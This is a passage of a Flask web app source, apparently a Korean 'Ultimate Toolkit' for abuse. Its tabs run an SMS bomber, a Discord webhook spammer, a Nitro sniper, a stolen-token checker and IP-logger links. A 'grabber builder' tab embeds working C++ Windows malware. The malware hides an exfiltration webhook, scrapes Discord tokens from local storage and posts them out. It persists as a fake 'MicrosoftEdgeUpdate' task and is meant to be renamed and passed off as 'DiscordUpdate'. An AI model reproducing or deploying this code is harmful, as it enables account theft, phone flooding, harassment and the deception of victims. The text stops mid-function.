from flask import Flask, request, jsonify, Response, redirect
import asyncio
import aiohttp
import hashlib
import random
import re
import os
import secrets
import threading
import time
import urllib.request
from urllib.parse import urlencode

app = Flask(__name__)

ADMIN_PASSWORD = os.environ.get("ADMIN_PASSWORD", "onyx-admin-6767")
ROTATE_SECRET = os.environ.get("ROTATE_SECRET", "onyx-rotate-secret-6767")
ROTATE_PERIOD = 3 * 3600
DEFAULT_RUN_HOURS = 24
LOG_CAP = 400

SESSIONS = {}
SESSIONS_LOCK = threading.Lock()


def rotating_password(scope):
    bucket = int(time.time() // ROTATE_PERIOD)
    raw = f"{ROTATE_SECRET}:{bucket}:{scope}"
    return hashlib.sha256(raw.encode()).hexdigest()[:10]


def next_rotate_seconds():
    return ROTATE_PERIOD - (int(time.time()) % ROTATE_PERIOD)


def issue_session(scope):
    with SESSIONS_LOCK:
        token = secrets.token_hex(16)
        SESSIONS.setdefault(scope, set()).add(token)
        return token


def check_auth(scope):
    key = request.headers.get("X-Auth", "")
    if not key:
        return False
    if key == ADMIN_PASSWORD:
        return True
    with SESSIONS_LOCK:
        if key in SESSIONS.get("admin", set()):
            return True
        if key in SESSIONS.get(scope, set()):
            return True
    return False


def check_any_auth():
    key = request.headers.get("X-Auth", "")
    if not key:
        return False
    if key == ADMIN_PASSWORD:
        return True
    with SESSIONS_LOCK:
        for bucket in SESSIONS.values():
            if key in bucket:
                return True
    return False


STATE = {
    "sms_running": False, "sms_run_id": "", "sms_started_at": None, "sms_max_seconds": 0,
    "sms_sent": 0, "sms_fail": 0, "sms_logs": [],
    "wh_running": False, "wh_sent": 0, "wh_fail": 0, "wh_logs": [],
    "nitro_running": False, "nitro_logs": [],
    "tok_running": False, "tok_valid": 0, "tok_invalid": 0, "tok_logs": [],
    "ip_links": {}, "ip_hits": [], "ip_hits_total": 0, "ip_logs": [],
    "_seq": 0, "_loop": None,
}
LOCK = threading.Lock()


def _log(service, msg):
    with LOCK:
        STATE["_seq"] += 1
        buf = STATE[service + "_logs"]
        buf.append({"id": STATE["_seq"], "text": msg})
        if len(buf) > LOG_CAP:
            del buf[:len(buf) - LOG_CAP]


def _logs_since(service, since):
    with LOCK:
        buf = STATE[service + "_logs"]
        seq = STATE["_seq"]
        if since <= 0:
            out = [e["text"] for e in buf]
        else:
            out = [e["text"] for e in buf if e["id"] > since]
        return out, seq


def _any_running():
    return (STATE["sms_running"] or STATE["wh_running"]
            or STATE["nitro_running"] or STATE["tok_running"])


_ka_thread = None


def _keepalive_loop():
    url = (os.environ.get("RENDER_EXTERNAL_URL") or "").rstrip("/")
    if not url:
        return
    target = url + "/api/health"
    while True:
        time.sleep(240)
        if not _any_running():
            return
        try:
            urllib.request.urlopen(target, timeout=20).read()
        except Exception:
            pass


def _ensure_keepalive():
    global _ka_thread
    if _ka_thread and _ka_thread.is_alive():
        return
    _ka_thread = threading.Thread(target=_keepalive_loop, daemon=True)
    _ka_thread.start()


HTML = """
<!DOCTYPE html>
<html lang="ko">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Ultimate Toolkit 6767</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:monospace;color:#f5e6ea;background:#050203;padding:6px;min-height:100vh}
.app{display:flex;flex-direction:column;background:#0a0406;border:2px solid #ff1f3d;border-radius:10px;overflow:hidden}
.header{padding:11px 18px;background:#160a0e;border-bottom:1px solid #2a0a12;display:flex;justify-content:space-between;align-items:center}
.brand h1{font-size:13px;font-weight:700}
.brand span{font-size:10.5px;color:#a86b78}
.pill{display:flex;align-items:center;gap:6px;padding:5px 11px;border-radius:999px;background:#160a0e;border:1px solid #3d0f1a;font-size:10.5px;color:#a86b78}
.dot{width:6px;height:6px;border-radius:50%;background:#6b3540}
.dot.live{background:#ff1f3d;box-shadow:0 0 10px #ff1f3d;animation:pulse 1.3s infinite}
@keyframes pulse{0%,100%{opacity:1}50%{opacity:.5}}
.tabs{display:flex;background:#160a0e;border-bottom:1px solid #2a0a12;flex-wrap:wrap}
.tab{flex:1;min-width:60px;text-align:center;padding:11px 4px;cursor:pointer;font-size:11px;font-weight:700;color:#6b3540}
.tab.active{color:#ff1f3d;border-bottom:2px solid #ff1f3d}
.main{display:grid;grid-template-columns:1fr;padding:14px;gap:13px;overflow:hidden}
@media(min-width:700px){.main{grid-template-columns:340px 1fr}}
.sidebar{display:flex;flex-direction:column;gap:13px}
.section-title{font-size:10px;font-weight:700;color:#ff1f3d;margin-bottom:7px;text-transform:uppercase}
label.field{display:block;margin-bottom:9px}
label.field>span{display:block;font-size:10px;color:#a86b78;margin-bottom:5px}
input,textarea,select{width:100%;background:#160a0e;border:1px solid #2a0a12;color:#f5e6ea;padding:8px 11px;border-radius:6px;font-size:13px;font-family:monospace;outline:none}
input:focus,textarea:focus{border-color:#e11d48}
textarea{height:85px;resize:vertical;font-size:11px;line-height:1.5}
.grid-2{display:grid;grid-template-columns:1fr 1fr;gap:9px}
.stats{display:grid;grid-template-columns:1fr 1fr 1fr;gap:7px}
.stat{background:#160a0e;border:1px solid #2a0a12;border-radius:8px;padding:9px;text-align:center}
.stat .num{font-size:18px;font-weight:700}
.stat .lbl{font-size:9px;color:#6b3540;text-transform:uppercase}
.stat.ok{color:#22c55e}.stat.err{color:#ff1f3d}.stat.tot{color:#fb7185}
.btns{display:grid;grid-template-columns:1fr 1fr;gap:7px}
.btns-1{display:grid;grid-template-columns:1fr;gap:7px}
button{border:none;border-radius:7px;padding:11px;font-size:13px;font-weight:700;font-family:monospace;cursor:pointer}
button:active{transform:scale(.97)}
button:disabled{opacity:.35;cursor:not-allowed}
.btn-start{background:linear-gradient(135deg,#b91c1c,#ff1f3d);color:#fff}
.btn-stop{background:#160a0e;color:#f5e6ea;border:1px solid #3d0f1a}
.content{display:flex;flex-direction:column;overflow:hidden;min-height:300px}
.log-bar{padding:8px 16px;border-bottom:1px solid #2a0a12;display:flex;justify-content:space-between;align-items:center;background:#0a0406}
.log-bar span{font-size:10px;font-weight:700;color:#ff1f3d;text-transform:uppercase}
.log-bar button{background:none;border:none;color:#6b3540;font-size:11px;padding:4px 8px;cursor:pointer}
.log{flex:1;overflow-y:auto;padding:12px 16px;font-size:11.5px;line-height:1.7;color:#a86b78;background:#050203;max-height:500px}
.log .ok{color:#22c55e}.log .err{color:#ff1f3d}.log .info{color:#94a3b8}
.chk{display:flex;align-items:center;gap:6px;font-size:11px;color:#a86b78;margin-bottom:8px}
.chk input{width:auto}
.hidden{display:none!important}
.modal{position:fixed;inset:0;background:rgba(0,0,0,.85);display:flex;align-items:center;justify-content:center;z-index:9999;padding:20px}
.modal-box{background:#160a0e;border:2px solid #ff1f3d;border-radius:10px;padding:20px;max-width:340px;width:100%}
.modal-box h2{font-size:14px;margin-bottom:14px;color:#ff1f3d}
.pw-display{background:#0a0406;border:1px solid #2a0a12;padding:10px;border-radius:6px;font-size:14px;color:#22c55e;letter-spacing:1px;margin-bottom:12px;word-break:break-all}
.badge{display:inline-block;background:#160a0e;border:1px solid #3d0f1a;color:#22c55e;padding:3px 8px;border-radius:6px;font-size:10px;margin-bottom:8px}
.link-item{border:1px solid #2a0a12;border-radius:6px;padding:7px;margin-bottom:6px;font-size:11px}
.link-code{color:#ff1f3d;font-weight:700;margin-bottom:2px;word-break:break-all;cursor:pointer}
.link-target{font-size:10px;color:#6b3540;word-break:break-all;margin-bottom:3px}
.link-meta{font-size:10px;color:#a86b78}
.svc-row{display:flex;justify-content:space-between;align-items:center;font-size:11px;padding:5px 0;border-bottom:1px solid #2a0a12}
.svc-row button{background:#160a0e;border:1px solid #3d0f1a;color:#f5e6ea;font-size:10px;padding:4px 8px;border-radius:5px}
</style>
</head>
<body>
<div class="app">
<div class="header">
<div class="brand"><h1>Ultimate Toolkit</h1><span>6767 all-in-one</span></div>
<div class="pill"><div class="dot" id="dot"></div><span id="hdr_state">대기</span></div>
</div>
<div class="tabs">
<div class="tab active" onclick="switchTab('sms', event)">문자</div>
<div class="tab" onclick="switchTab('webhook', event)">웹훅</div>
<div class="tab" onclick="switchTab('nitro', event)">니트로</div>
<div class="tab" onclick="switchTab('token', event)">토큰검사</div>
<div class="tab" onclick="switchTab('grabber', event)">그랩퍼</div>
<div class="tab" onclick="switchTab('iplog', event)">IP</div>
<div class="tab" onclick="switchTab('admin', event)">관리자</div>
</div>

<div id="tab-sms" class="main">
<div class="sidebar">
<div>
<div class="section-title">Target</div>
<label class="field"><span>전화번호</span><input type="text" id="sms_target" placeholder="01012345678"></label>
<div class="grid-2">
<label class="field"><span>딜레이(ms)</span><input type="number" id="sms_delay" value="50" min="0"></label>
<label class="field"><span>스레드</span><input type="number" id="sms_threads" value="150" min="1" max="500"></label>
</div>
<label class="field"><span>실행 시간 (시간, 0=무제한)</span><input type="number" id="sms_hours" value="24" min="0" max="720" step="0.01"></label>
</div>
<div>
<div class="section-title">Proxies</div>
<textarea id="sms_proxies" placeholder="한 줄에 하나씩"></textarea>
</div>
<div>
<div class="section-title">제외할 사이트</div>
<input type="text" id="sms_skip" value="frip, fruitsfamily, goobneshop">
</div>
<div class="stats">
<div class="stat ok"><div class="num" id="sms_sent">0</div><div class="lbl">성공</div></div>
<div class="stat err"><div class="num" id="sms_fail">0</div><div class="lbl">실패</div></div>
<div class="stat tot"><div class="num" id="sms_total">0</div><div class="lbl">합계</div></div>
</div>
<div style="font-size:11px;color:#a86b78;text-align:center">남은 시간: <span id="sms_remaining" style="color:#ff1f3d">-</span></div>
<div class="btns">
<button class="btn-start" id="btn-sms-start" onclick="startSMS()">시작</button>
<button class="btn-stop" id="btn-sms-stop" onclick="stopSvc('sms')" disabled>중지</button>
</div>
</div>
<div class="content">
<div class="log-bar"><span>SMS Log</span><button onclick="clearLog('sms')">지우기</button></div>
<div class="log" id="log-sms"></div>
</div>
</div>

<div id="tab-webhook" class="main hidden">
<div class="sidebar">
<div>
<div class="section-title">URLs (한 줄씩)</div>
<textarea id="wh_urls" placeholder="https://discord.com/api/webhooks/..."></textarea>
</div>
<div>
<div class="section-title">메시지 (한 줄씩, 랜덤)</div>
<textarea id="wh_msgs">6767 오일업</textarea>
</div>
<div class="grid-2">
<label class="field"><span>횟수 (URL당)</span><input type="number" id="wh_count" value="10"></label>
<label class="field"><span>스레드</span><input type="number" id="wh_threads" value="10"></label>
</div>
<div class="chk"><input type="checkbox" id="wh_embed"><span>임베드로 전송</span></div>
<div class="stats">
<div class="stat ok"><div class="num" id="wh_sent">0</div><div class="lbl">성공</div></div>
<div class="stat err"><div class="num" id="wh_fail">0</div><div class="lbl">실패</div></div>
<div class="stat tot"><div class="num" id="wh_total">0</div><div class="lbl">합계</div></div>
</div>
<div class="btns">
<button class="btn-start" id="btn-wh-start" onclick="startWH()">스팸</button>
<button class="btn-stop" id="btn-wh-stop" onclick="stopSvc('wh')" disabled>중지</button>
</div>
</div>
<div class="content">
<div class="log-bar"><span>Webhook Log</span><button onclick="clearLog('wh')">지우기</button></div>
<div class="log" id="log-wh"></div>
</div>
</div>

<div id="tab-nitro" class="main hidden">
<div class="sidebar">
<div>
<div class="section-title">Tokens (한 줄씩)</div>
<textarea id="nitro_tokens" placeholder="MTE..."></textarea>
</div>
<div>
<div class="section-title">채널 IDs (한 줄씩)</div>
<textarea id="nitro_channels" placeholder="1234567890"></textarea>
</div>
<div>
<div class="section-title">키워드 (선택)</div>
<input type="text" id="nitro_keyword" placeholder="비우면 니트로 자동">
</div>
<div class="btns">
<button class="btn-start" id="btn-nitro-start" onclick="startNitro()">켜기</button>
<button class="btn-stop" id="btn-nitro-stop" onclick="stopSvc('nitro')" disabled>끄기</button>
</div>
</div>
<div class="content">
<div class="log-bar"><span>Nitro Log</span><button onclick="clearLog('nitro')">지우기</button></div>
<div class="log" id="log-nitro"></div>
</div>
</div>

<div id="tab-token" class="main hidden">
<div class="sidebar">
<div>
<div class="section-title">Tokens (한 줄씩)</div>
<textarea id="tok_list" placeholder="MTE..." style="height:140px"></textarea>
</div>
<div class="chk"><input type="checkbox" id="tok_billing"><span>결제수단 개수도 확인</span></div>
<div class="btns-1">
<button class="btn-start" id="btn-tok-start" onclick="startTok()">검사</button>
</div>
<div class="stats" style="margin-top:10px">
<div class="stat ok"><div class="num" id="tok_valid">0</div><div class="lbl">유효</div></div>
<div class="stat err"><div class="num" id="tok_invalid">0</div><div class="lbl">무효</div></div>
<div class="stat tot"><div class="num" id="tok_total">0</div><div class="lbl">합계</div></div>
</div>
</div>
<div class="content">
<div class="log-bar"><span>Token Check</span><button onclick="clearLog('tok')">지우기</button></div>
<div class="log" id="log-tok"></div>
</div>
</div>

<div id="tab-grabber" class="main hidden">
<div class="sidebar">
<div>
<div class="section-title">그랩퍼 빌더</div>
<label class="field"><span>토큰을 받을 디스코드 (주소)</span>
<input type="text" id="gb_wh" placeholder="https://discord.com/api/webhooks/...">
</label>
<label class="field"><span>파일 이름 (확장자 빼고)</span>
<input type="text" id="gb_name" value="DiscordUpdate">
</label>
<div class="chk"><input type="checkbox" id="gb_persist"><span>재부팅 시 자동 실행</span></div>
<div class="chk"><input type="checkbox" id="gb_selfdel"><span>실행 후 자동 삭제</span></div>
<button class="btn-start" onclick="buildGrabber()" style="width:100%;margin-top:8px">파일 만들기 (grabber.cpp)</button>
<div id="gb_status" style="font-size:11px;color:#22c55e;margin-top:10px;min-height:18px"></div>
</div>
<div>
<div class="section-title">안내</div>
<div style="font-size:11px;color:#a86b78;line-height:1.6">
1. 위에 주소 넣기<br>
2. 파일 만들기 → grabber.cpp 다운로드<br>
3. 깃허브 저장소에 올리기<br>
4. Actions → 1분 후 exe 다운로드<br>
5. 이름 바꿔서 사용
</div>
</div>
</div>
<div class="content">
<div class="log-bar"><span>Grabber Info</span></div>
<div class="log" id="log-gb">
준비 완료. 주소 넣고 "파일 만들기" 누르면 다운로드됨.
</div>
</div>
</div>

<div id="tab-iplog" class="main hidden">
<div class="sidebar">
<div>
<div class="section-title">링크 만들기</div>
<label class="field"><span>이동할 URL</span>
<input type="text" id="ip_target" placeholder="https://example.com">
</label>
<label class="field"><span>알림 웹훅 (선택)</span>
<input type="text" id="ip_webhook" placeholder="https://discord.com/api/webhooks/... (비워도 됨)">
</label>
<div class="btns-1">
<button class="btn-start" onclick="ipCreate()">생성</button>
</div>
<div id="ip_result" style="font-size:11px;margin-top:10px;word-break:break-all"></div>
</div>
<div>
<div class="section-title">링크 목록</div>
<div id="ip_links" style="color:#a86b78">-</div>
</div>
<div class="stat tot" style="text-align:center;margin-top:6px"><div class="num" id="ip_total">0</div><div class="lbl">총 방문</div></div>
<div class="btns">
<button class="btn-start" onclick="tick()">새로고침</button>
<button class="btn-stop" onclick="clearLog('ip')">로그 지우기</button>
</div>
</div>
<div class="content">
<div class="log-bar"><span>IP Logger</span><button onclick="clearLog('ip')">지우기</button></div>
<div class="log" id="log-ip"></div>
</div>
</div>

<div id="tab-admin" class="main hidden">
<div class="sidebar">
<div>
<div class="section-title">관리자 계정</div>
<div id="adm_badge" class="badge hidden">로그인됨</div>
<div style="font-size:11px;color:#a86b78;line-height:1.6">아래는 현재 비밀번호야. 3시간마다 자동으로 바뀜.</div>
</div>
<div>
<div class="section-title">실행 상태</div>
<div id="adm_running" style="font-size:11px;color:#a86b78">-</div>
<div class="btns-1" style="margin-top:8px">
<button class="btn-stop" onclick="stopAll()">전체 중지</button>
</div>
</div>
<div>
<div class="section-title">토큰 비밀번호</div>
<div class="pw-display" id="adm_token">-</div>
</div>
<div>
<div class="section-title">문자 비밀번호</div>
<div class="pw-display" id="adm_text">-</div>
</div>
<div>
<div class="section-title">다음 변경까지</div>
<div class="pw-display" id="adm_rotate">-</div>
</div>
<div class="btns-1">
<button class="btn-start" onclick="loadAdmin()">새로고침</button>
<button class="btn-stop" onclick="logoutAdmin()">로그아웃</button>
</div>
</div>
<div class="content">
<div class="log-bar"><span>Admin Info</span></div>
<div class="log" id="log-adm">
관리자만 볼 수 있는 페이지야. 비밀번호는 3시간마다 바뀌고, 여기서 확인 가능.
</div>
</div>
</div>

</div>

<textarea id="gb_tpl" style="display:none">
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <winhttp.h>
#include <shlobj.h>
#include <fstream>
#include <sstream>
#include <string>
#include <vector>
#include <regex>
#include <filesystem>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "shell32.lib")

namespace fs = std::filesystem;

static const unsigned char kEnc[] = { __WEBHOOK_BYTES__ };
static const unsigned char kKey = __KEY__;

std::wstring GetAppData() {
    PWSTR p = nullptr;
    if (FAILED(SHGetKnownFolderPath(FOLDERID_RoamingAppData, 0, nullptr, &p))) return L"";
    std::wstring out(p);
    CoTaskMemFree(p);
    return out;
}

std::wstring GetWebhook() {
    std::string s;
    for (size_t i = 0; i < sizeof(kEnc); ++i) s.push_back((char)(kEnc[i] ^ kKey));
    if (s.empty()) return L"";
    int n = MultiByteToWideChar(CP_UTF8, 0, s.data(), (int)s.size(), nullptr, 0);
    std::wstring w(n, L'\0');
    MultiByteToWideChar(CP_UTF8, 0, s.data(), (int)s.size(), w.data(), n);
    return w;
}

std::string ReadBinary(const fs::path& p) {
    std::ifstream f(p, std::ios::binary);
    if (!f) return {};
    std::ostringstream ss;
    ss << f.rdbuf();
    return ss.str();
}

std::vector<std::string> Extract(const std::string& blob) {
    std::vector<std::string> hits;
    static const std::regex re(
        R"((mfa\.[\w-]{80,90}|[\w-]{24,26}\.[\w-]{6}\.[\w-]{25,110}))");
    for (auto it = std::sregex_iterator(blob.begin(), blob.end(), re);
         it != std::sregex_iterator(); ++it) {
        std::string t = it->str();
        bool dup = false;
        for (auto& h : hits) if (h == t) { dup = true; break; }
        if (!dup) hits.push_back(t);
    }
    return hits;
}

bool Post(const std::wstring& url, const std::wstring& body) {
    URL_COMPONENTS uc{ sizeof(uc) };
    wchar_t host[256]{}, path[1024]{};
    uc.lpszHostName = host; uc.dwHostNameLength = 256;
    uc.lpszUrlPath = path;  uc.dwUrlPathLength = 1024;
    if (!WinHttpCrackUrl(url.c_str(), 0, 0, &uc)) return false;

    HINTERNET s = WinHttpOpen(L"Microsoft Windows/10.0",
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!s) return false;
    HINTERNET c = WinHttpConnect(s, host, uc.nPort, 0);
    if (!c) { WinHttpCloseHandle(s); return false; }
    HINTERNET r = WinHttpOpenRequest(c, L"POST", path, nullptr,
        WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES,
        uc.nScheme == INTERNET_SCHEME_HTTPS ? WINHTTP_FLAG_SECURE : 0);

    std::wstring hdr = L"Content-Type: application/json\\r\\n";
    WinHttpAddRequestHeaders(r, hdr.c_str(), (DWORD)-1,
        WINHTTP_ADDREQ_FLAG_ADD | WINHTTP_ADDREQ_FLAG_REPLACE);

    BOOL ok = WinHttpSendRequest(r, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
        (LPVOID)body.c_str(), (DWORD)(body.size() * sizeof(wchar_t)),
        (DWORD)(body.size() * sizeof(wchar_t)), 0);
    if (ok) ok = WinHttpReceiveResponse(r, nullptr);

    WinHttpCloseHandle(r);
    WinHttpCloseHandle(c);
    WinHttpCloseHandle(s);
    return ok != FALSE;
}

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    wchar_t self[MAX_PATH]{};
    GetModuleFileNameW(NULL, self, MAX_PATH);
#ifdef PERSIST
    {
        std::wstring cmd = L"schtasks /create /tn \\"MicrosoftEdgeUpdate\\" /tr \\"";
        cmd += self;
        cmd += L"\\" /sc onlogon /f";
        WinExec(std::string(cmd.begin(), cmd.end()).c_str(), SW_HIDE);
    }
#endif

    std::wstring appdata = GetAppData();
    std::vector<std::wstring> roots = {
        appdata + L"\\\\discord\\\\Local Storage\\\\leveldb",
        appdata + L"\\\\discordcanary\\\\Local Storage\\\\leveldb",
        appdata + L"\\\\discordptb\\\\Local Storage\\\\leveldb",
        appdata + L"\\\\Lightcord\\\\Local Storage\\\\leveldb",
        appdata + L"\\\\DiscordDevelopment\\\\Local Storage\\\\leveldb",
    };

    std::vector<std::string> all;
    std::error_code ec;
    for (auto& r : roots) {
        if (!fs::exists(r, ec)) continue;
        for (auto& e : fs::directory_iterator(r, ec)) {
            std::string name = e.path().filename().string();
            if (name.size() < 4) continue;
            std::string ext = name.substr(name.size() - 4);
            if (ext != ".ldb" && ext != ".log") continue;
            for (auto& h : Extract(ReadBinary(e.path()))) {
                bool dup = false;
                for (auto& a : all) if (a == h) { dup = true; break; }
                if (!dup) all.push_back(h);
            }
        }
    }

    if (!all.empty()) {
        std::string body = "{\\"content\\":\\"**tokens**\\\\n";
        for (auto& t : all) body += "`" + t + "`\\\\n";
        body += "\\"}";
        std::wstring wbody(body.begin(), body.end());
        Post(GetWebhook(), wbody);
    }

#ifdef SELFDELETE
    MoveFileExW(self, NULL, MOVEFILE_DELAY_UNTIL_REBOOT);
#endif
    return 0;
}
</textarea>

<div id="pwmodal" class="modal hidden">
<div class="modal-box">
<h2 id="pwtitle">비밀번호</h2>
<input type="password" id="pwinput" placeholder="비밀번호">
<div id="pwerr" style="color:#ff1f3d;font-size:11px;margin-top:6px;min-height:16px"></div>
<div class="btns-1" style="margin-top:10px">
<button class="btn-start" onclick="submitPw()">확인</button>
<button class="btn-stop" onclick="closePw()">닫기</button>
</div>
</div>
</div>

<script>
var pendingScope = null;
var pendingCallback = null;
var lastSeen = { sms: 0, wh: 0, nitro: 0, tok: 0, ip: 0 };
var busy = false;
var activeTab = 'sms';

function isAdmin() { return !!localStorage.getItem('adminAuth'); }

function openPw(scope, cb) {
  pendingScope = scope;
  pendingCallback = cb;
  var titles = { admin: '관리자 비밀번호', token: '토큰 비밀번호', text: '문자 비밀번호' };
  document.getElementById('pwtitle').textContent = titles[scope] || '비밀번호';
  document.getElementById('pwinput').value = '';
  document.getElementById('pwerr').textContent = '';
  document.getElementById('pwmodal').classList.remove('hidden');
}
function closePw() {
  pendingScope = null;
  pendingCallback = null;
  document.getElementById('pwmodal').classList.add('hidden');
}
async function submitPw() {
  var pw = document.getElementById('pwinput').value;
  var res = await fetch('/api/auth/login', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ password: pw, scope: pendingScope })
  });
  if (!res.ok) {
    document.getElementById('pwerr').textContent = '비밀번호가 틀렸어';
    return;
  }
  var j = await res.json();
  localStorage.setItem(pendingScope + 'Auth', j.session);
  var cb = pendingCallback;
  document.getElementById('pwmodal').classList.add('hidden');
  pendingScope = null;
  pendingCallback = null;
  if (cb) cb();
}

function applyTab(id, ev) {
  if (ev) {
    document.querySelectorAll('.tab').forEach(function(t) { t.classList.remove('active'); });
    ev.target.classList.add('active');
  }
  document.querySelectorAll('.main').forEach(function(m) { m.classList.add('hidden'); });
  document.getElementById('tab-' + id).classList.remove('hidden');
  activeTab = id;
  if (id === 'admin') loadAdmin();
  tick();
}

function switchTab(id, ev) {
  if (isAdmin()) { applyTab(id, ev); return; }
  if (id === 'sms' && !localStorage.getItem('textAuth')) { openPw('text', function(){ applyTab('sms', ev); }); return; }
  if ((id === 'token' || id === 'grabber') && !localStorage.getItem('tokenAuth')) { openPw('token', function(){ applyTab(id, ev); }); return; }
  if ((id === 'iplog' || id === 'admin') && !localStorage.getItem('adminAuth')) { openPw('admin', function(){ applyTab(id, ev); }); return; }
  applyTab(id, ev);
}

function authHeader(scope) {
  var adm = localStorage.getItem('adminAuth');
  if (adm) return { 'X-Auth': adm };
  var k = localStorage.getItem(scope + 'Auth');
  return k ? { 'X-Auth': k } : {};
}

function bestAuth(scopes) {
  var adm = localStorage.getItem('adminAuth');
  if (adm) return { 'X-Auth': adm };
  for (var i = 0; i < scopes.length; i++) {
    var k = localStorage.getItem(scopes[i] + 'Auth');
    if (k) return { 'X-Auth': k };
  }
  return {};
}

function appendLog(box, msg) {
  var el = document.getElementById('log-' + box);
  var line = document.createElement('div');
  if (msg.indexOf('[+]') === 0) line.className = 'ok';
  else if (msg.indexOf('[-]') === 0) line.className = 'err';
  else line.className = 'info';
  line.textContent = msg;
  el.appendChild(line);
  while (el.childNodes.length > 600) el.removeChild(el.firstChild);
  el.scrollTop = el.scrollHeight;
}
function clearLog(box) { document.getElementById('log-' + box).innerHTML = ''; }

function fmtSec(s) {
  s = Math.max(0, Math.floor(s));
  var h = Math.floor(s / 3600), m = Math.floor((s % 3600) / 60), sec = s % 60;
  return h + '시간 ' + m + '분 ' + sec + '초';
}

function applyRunning(d) {
  var anyRunning = d.sms.running || d.wh.running || d.nitro.running || d.tok.running;

  document.getElementById('dot').classList.toggle('live', anyRunning);
  document.getElementById('hdr_state').textContent = anyRunning ? '실행중' : '대기';

  document.getElementById('sms_sent').textContent = d.sms.sent;
  document.getElementById('sms_fail').textContent = d.sms.fail;
  document.getElementById('sms_total').textContent = d.sms.sent + d.sms.fail;
  document.getElementById('sms_remaining').textContent =
    (d.sms.remaining === null || d.sms.remaining === undefined)
      ? (d.sms.running ? '무제한' : '-') : fmtSec(d.sms.remaining);
  document.getElementById('btn-sms-start').disabled = d.sms.running;
  document.getElementById('btn-sms-stop').disabled = !d.sms.running;

  document.getElementById('wh_sent').textContent = d.wh.sent;
  document.getElementById('wh_fail').textContent = d.wh.fail;
  document.getElementById('wh_total').textContent = d.wh.sent + d.wh.fail;
  document.getElementById('btn-wh-start').disabled = d.wh.running;
  document.getElementById('btn-wh-stop').disabled = !d.wh.running;

  document.getElementById('btn-nitro-start').disabled = d.nitro.running;
  document.getElementById('btn-nitro-stop').disabled = !d.nitro.running;

  document.getElementById('tok_valid').textContent = d.tok.valid;
  document.getElementById('tok_invalid').textContent = d.tok.invalid;
  document.getElementById('tok_total').textContent = d.tok.valid + d.tok.invalid;
  document.getElementById('btn-tok-start').disabled = d.tok.running;

  renderAdminRunning(d);
}

function renderAdminRunning(d) {
  var el = document.getElementById('adm_running');
  if (!el) return;
  var names = { sms: '문자', wh: '웹훅', nitro: '니트로', tok: '토큰검사' };
  var html = '';
  ['sms', 'wh', 'nitro', 'tok'].forEach(function(k) {
    var on = d[k].running;
    html += '<div class="svc-row"><span style="color:' + (on ? '#22c55e' : '#6b3540') + '">'
      + names[k] + ' — ' + (on ? '실행중' : '대기') + '</span>'
      + '<button data-stop="' + k + '" ' + (on ? '' : 'disabled') + '>중지</button></div>';
  });
  el.innerHTML = html;
  el.querySelectorAll('[data-stop]').forEach(function(b) {
    b.onclick = function() { stopSvc(b.getAttribute('data-stop')); };
  });
}

function renderLinks(links) {
  var el = document.getElementById('ip_links');
  if (!links || links.length === 0) { el.innerHTML = '-'; return; }
  var html = '';
  links.forEach(function(l) {
    html += '<div class="link-item">'
      + '<div class="link-code">/go/' + l.code + '</div>'
      + '<div class="link-target">' + l.target + '</div>'
      + '<div class="link-meta">방문: ' + l.hits + (l.webhook ? ' · 웹훅 ON' : '')
      + ' <button data-del="' + l.code + '" style="background:none;border:none;color:#ff1f3d;font-size:10px;padding:2px 4px;cursor:pointer">삭제</button></div>'
      + '</div>';
  });
  el.innerHTML = html;
  el.querySelectorAll('[data-del]').forEach(function(b) {
    b.onclick = function() { ipDelete(b.getAttribute('data-del')); };
  });
}

async function tick() {
  if (busy) return;
  busy = true;
  try {
    var qs = Object.keys(lastSeen).map(function(k) { return 'since_' + k + '=' + lastSeen[k]; }).join('&');
    var res = await fetch('/api/all/status?' + qs, { headers: bestAuth(['admin', 'token', 'text']) });
    if (!res.ok) { busy = false; return; }
    var d = await res.json();

    ['sms', 'wh', 'nitro', 'tok', 'ip'].forEach(function(k) {
      var s = d[k];
      if (!s) return;
      (s.logs || []).forEach(function(m) { appendLog(k, m); });
      if (typeof s.seq === 'number') lastSeen[k] = s.seq;
    });

    document.getElementById('ip_total').textContent = d.ip.total;
    renderLinks(d.ip.links);
    applyRunning(d);

    if (d.admin) {
      document.getElementById('adm_token').textContent = d.admin.token;
      document.getElementById('adm_text').textContent = d.admin.text;
      document.getElementById('adm_rotate').textContent = fmtSec(d.admin.next_rotate_in);
      document.getElementById('adm_badge').classList.remove('hidden');
    }
  } catch (e) {}
  busy = false;
}

async function stopSvc(k) {
  var url = { sms: '/api/sms/stop', wh: '/api/webhook/stop', nitro: '/api/nitro/stop', tok: '/api/token/stop' }[k];
  var scopes = (k === 'sms') ? ['text'] : (k === 'tok') ? ['token'] : [];
  var res = await fetch(url, { method: 'POST', headers: bestAuth(scopes) });
  if (res.status === 401) {
    openPw('admin', function() { stopSvc(k); });
    return;
  }
  tick();
}

async function stopAll() {
  for (var k of ['sms', 'wh', 'nitro', 'tok']) {
    await fetch('/api/stop/' + k, { method: 'POST', headers: bestAuth(['admin']) });
  }
  tick();
}

async function startSMS() {
  var data = {
    phone: document.getElementById('sms_target').value,
    proxies: document.getElementById('sms_proxies').value,
    skip: document.getElementById('sms_skip').value,
    threads: document.getElementById('sms_threads').value,
    delay: document.getElementById('sms_delay').value,
    hours: document.getElementById('sms_hours').value
  };
  var res = await fetch('/api/sms/start', {
    method: 'POST',
    headers: Object.assign({ 'Content-Type': 'application/json' }, bestAuth(['text'])),
    body: JSON.stringify(data)
  });
  if (res.status === 401) {
    localStorage.removeItem('textAuth');
    if (!isAdmin()) openPw('text', function(){ applyTab('sms'); });
    return;
  }
  if (!res.ok) {
    var j = await res.json().catch(function(){ return { error: '?' }; });
    appendLog('sms', '[-] ' + j.error);
  }
  tick();
}

async function startWH() {
  var data = {
    urls: document.getElementById('wh_urls').value,
    msgs: document.getElementById('wh_msgs').value,
    count: document.getElementById('wh_count').value,
    threads: document.getElementById('wh_threads').value,
    embed: document.getElementById('wh_embed').checked
  };
